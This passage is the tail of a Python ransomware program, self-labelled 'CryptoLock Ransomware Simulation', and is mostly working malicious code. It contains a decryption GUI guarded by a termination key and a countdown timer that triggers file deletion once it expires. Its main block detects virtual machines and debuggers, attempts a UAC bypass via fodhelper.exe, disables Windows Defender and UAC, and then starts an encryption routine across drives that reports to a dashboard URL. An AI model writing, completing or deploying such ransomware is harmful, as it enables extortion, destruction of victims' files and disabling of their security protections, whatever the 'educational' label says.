        countdown_dialog.mainloop()

    def close_application(self):
        try:
            self.destroy()
        except Exception as e:
            print(f"Exception when closing: {e}")

    def on_close_window(self):
        dialog = TerminationKeyDialog(self, ICON_PATH)
        self.wait_window(dialog)
        if dialog.result == TERMINATION_KEY:
            self.destroy()
        else:
            messagebox.showerror("Error", "Incorrect termination key.")
            return

    def decrypt_file(self, file_path, key):
        try:
            with open(file_path, 'rb') as f:
                iv = f.read(16)
                encrypted_data = f.read()
            cipher = AES.new(key, AES.MODE_CBC, iv)
            decrypted_data = unpad(cipher.decrypt(encrypted_data), AES.block_size)
            original_file_path = file_path.rsplit('.encrypted', 1)[0]
            with open(original_file_path, 'wb') as f:
                f.write(decrypted_data)
            os.remove(file_path)
            self.log(f"Successfully decrypted: {file_path}")
            return True
        except Exception as e:
            self.log(f"Failed to decrypt: {file_path} | Error: {e}")
            return False

    def load_timer_state(self):
        try:
            with open(TIMER_STATE_FILE, 'r') as f:
                state = f.read().strip()
                if not state:
                    logging.info("No timer state found - creating new timer")
                    self.reset_timer()
                else:
                    self.closing_time = datetime.fromtimestamp(float(state))
                    time_diff = (self.closing_time - datetime.now()).total_seconds()
                    
                    logging.info(f"Timer state loaded: {time_diff:.0f} seconds remaining")
                    
                    if datetime.now() >= self.closing_time:
                        logging.warning("Timer expired - starting deletion sequence")
                        self.timer_label.config(text="Time is up!")
                        messagebox.showinfo("Notification", "Time has expired. Initiating deletion sequence.")
                        self.begin_deletion_sequence()
                    else:
                        logging.info(f"Timer active - {time_diff:.0f} seconds remaining")
                        self.update_timer()
        except (FileNotFoundError, ValueError) as e:
            logging.info(f"Timer state file error: {e} - creating new timer")
            self.reset_timer()

    def update_timer(self):
        remaining_time = self.closing_time - datetime.now()
        if remaining_time.total_seconds() > 0:
            self.timer_label.config(text=f"Time remaining: {str(remaining_time).split('.')[0]}")
            self.timer_update_id = self.after(1000, self.update_timer)
        else:
            self.timer_label.config(text="Your Time is up!")
            self.begin_deletion_sequence()

    def reset_timer(self):
        self.closing_time = datetime.now() + timedelta(minutes=5)
        with open(TIMER_STATE_FILE, 'w') as f:
            f.write(str(self.closing_time.timestamp()))
        self.update_timer()

    def reset_timer_state(self):
        with open(TIMER_STATE_FILE, 'w') as f:
            f.write("")
        self.timer_label.config(text="No active countdown.")

    def delete_timer_state_file(self):
        try:
            os.remove(TIMER_STATE_FILE)
        except FileNotFoundError:
            pass

    def delete_timer_and_machine_id_files(self):
        try:
            os.remove(TIMER_STATE_FILE)
        except FileNotFoundError:
            pass

        drives = [f"{d}:\\" for d in "ABCDEFGHIJKLMNOPQRSTUVWXYZ" if os.path.exists(f"{d}:\\")]
        for drive in drives:
            machine_id_path = os.path.join(drive, "Machine_id.txt")
            try:
                os.remove(machine_id_path)
            except FileNotFoundError:
                pass

    def begin_deletion_sequence(self):
        if not self.stop_deletion:
            self.log("Time is up. Starting file deletion sequence.", "red")
            self.deletion_dialog = DeletionCountdownDialog(self, self.stop_deletion_process)
            self.deletion_process()

    def deletion_process(self):
        self.log("Deletion process initiated.", "yellow")
        self.deletion_thread = threading.Thread(target=self.delete_files_with_timing, daemon=True)
        self.deletion_thread.start()

    def delete_files_with_timing(self):
        # SAFE TESTING MODE: Only delete from testing directory
        drives = [r'C:\Users\Vashu\testing']
        excluded_directories = {'System Volume Information', '$RECYCLE.BIN', 'Windows'}
        excluded_files = {'Machine_id.txt', 'read_me_for_decryption.txt'}

        # *** FIXED INDENTATION HERE ***
        def handle_deletion(directory):
            for current_directory, directories, files in os.walk(directory, topdown=False):
                if any(excluded in current_directory for excluded in excluded_directories):
                    continue

                for file in files:
                    if file in excluded_files:
                        continue
                    file_path = os.path.join(current_directory, file)
                    if not os.access(file_path, os.W_OK):
                        self.log(f"Access denied to {file_path}. Skipping.")
                        continue
                    if self.stop_event.is_set():
                        self.log("Stop signal received. Ending deletion process.", 'orange')
                        return

                    try:
                        os.remove(file_path)
                        self.log(f"Deleted: {file_path}")
                    except PermissionError as e:
                        self.log(f"Permission Error: {e}. Skipping file: {file_path}")
                    except Exception as e:
                        self.log(f"Error during deletion of {file_path}: {e}")
                    
                    time.sleep(5) # This was indented one level too far, moved it out of the except block

                    if not directories and not files:
                        self.log(f"All files have been deleted from {current_directory}.")

        for drive in drives:
            d_data_path = os.path.join(drive, 'D-Data')
            if os.path.exists(d_data_path):
                self.log(f"Starting deletion in {d_data_path}.")
                handle_deletion(d_data_path)
                if self.stop_event.is_set():
                    return
        for drive in drives:
            self.log(f"Starting deletion in {drive}.")
            handle_deletion(drive)
            if self.stop_event.is_set():
                break
    # *** FIXED INDENTATION ENDING HERE ***


if __name__ == "__main__":
    # ============================================================================
    # ANTI-ANALYSIS CHECKS - Run before any malicious activity
    # ============================================================================
    logging.info("CryptoLock Ransomware Simulation Starting...")
    logging.info("Educational Use Only - Authorized Testing Environment")
    
    # Perform anti-analysis checks
    # Set exit_on_detection=True to exit if VM/debugger detected (production mode)
    # Set exit_on_detection=False for testing (will warn but continue)
    anti_analysis_results = perform_anti_analysis_checks(exit_on_detection=False)
    
    if not anti_analysis_results['safe_to_proceed']:
        logging.warning("⚠️  Proceeding despite detection (testing mode)")
        logging.warning("⚠️  In production, ransomware would exit here")
    
    # ============================================================================
    # UAC BYPASS & PRIVILEGE ESCALATION
    # ============================================================================
    # Attempt UAC bypass if not running as admin
    # This will exit current process and start elevated one if successful
    if not check_admin_privileges():
        logging.info("Not running with administrator privileges")
        logging.info("Attempting UAC bypass via fodhelper.exe...")
        uac_bypass_fodhelper()  # This exits if successful
        # If we reach here, bypass failed - continue without admin
        logging.warning("⚠️  UAC bypass failed - continuing with limited privileges")
    else:
        logging.info("✓ Already running with administrator privileges")
    
    # ============================================================================
    # DISABLE WINDOWS SECURITY (If Admin)
    # ============================================================================
    if check_admin_privileges():
        logging.info("Administrator privileges confirmed - disabling security features...")
        security_results = disable_all_security_features()
        
        if security_results['defender_disabled']:
            logging.info("✓ Windows Defender successfully disabled")
        if security_results['uac_disabled']:
            logging.info("✓ UAC permanently disabled (takes effect after reboot)")
    else:
        logging.warning("⚠️  Limited privileges - skipping security disabling")
    
    # ============================================================================
    # MAIN EXECUTION
    # ============================================================================
    machine_id = load_machine_id()
    if machine_id:
        logging.info("Existing machine ID found - launching decryption UI")
        app = DecryptorApp()
        app.mainloop()
    else:
        logging.info("No machine ID found - initiating encryption sequence")
        encryption_tool = EncryptionTool(DRIVES_TO_ENCRYPT, EXTENSIONS_TO_ENCRYPT, DASHBOARD_URL, MAX_ATTEMPTS, DELAY)
        encryption_tool.execute()
        app = DecryptorApp()
        app.mainloop()